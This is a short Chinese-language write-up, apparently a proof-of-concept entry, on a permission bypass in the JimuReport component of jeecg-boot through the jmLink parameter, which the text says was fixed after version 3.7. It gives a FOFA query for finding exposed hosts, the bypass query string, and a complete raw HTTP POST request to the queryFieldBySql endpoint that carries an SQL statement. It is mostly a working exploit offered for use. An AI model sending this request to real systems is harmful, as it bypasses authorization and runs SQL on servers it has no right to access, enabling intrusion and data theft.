# jeecg-boot系统接口jmLink权限绕过漏洞

jeecg-boot系统中积木报表权限绕过漏洞，通过访问ji mureport时默认的权限校验接口进行绕过，在3.7之后被修复，可通过这个漏洞访问到所有先前积木报表相关的漏洞。

## fofa

```yaml
body="jeecg-boot"
```



## poc

```
?previousPage=xxx&jmLink=YWFhfHxiYmI=&token=123123 
```



```yaml
POST /jeecg-boot/jmreport/queryFieldBySql?previousPage=xxx&jmLink=YWFhfHxiYmI=&token=123123 HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Baiduspider/2.0; http://www.baidu.com/search/spider.html)
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Type: application/json
Cache-Control: no-cache
Pragma: no-cache
Host: 192.168.131.100:8088
Content-Length: 21
 
{"sql":"select '1' "}
```

![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408031043768.png)

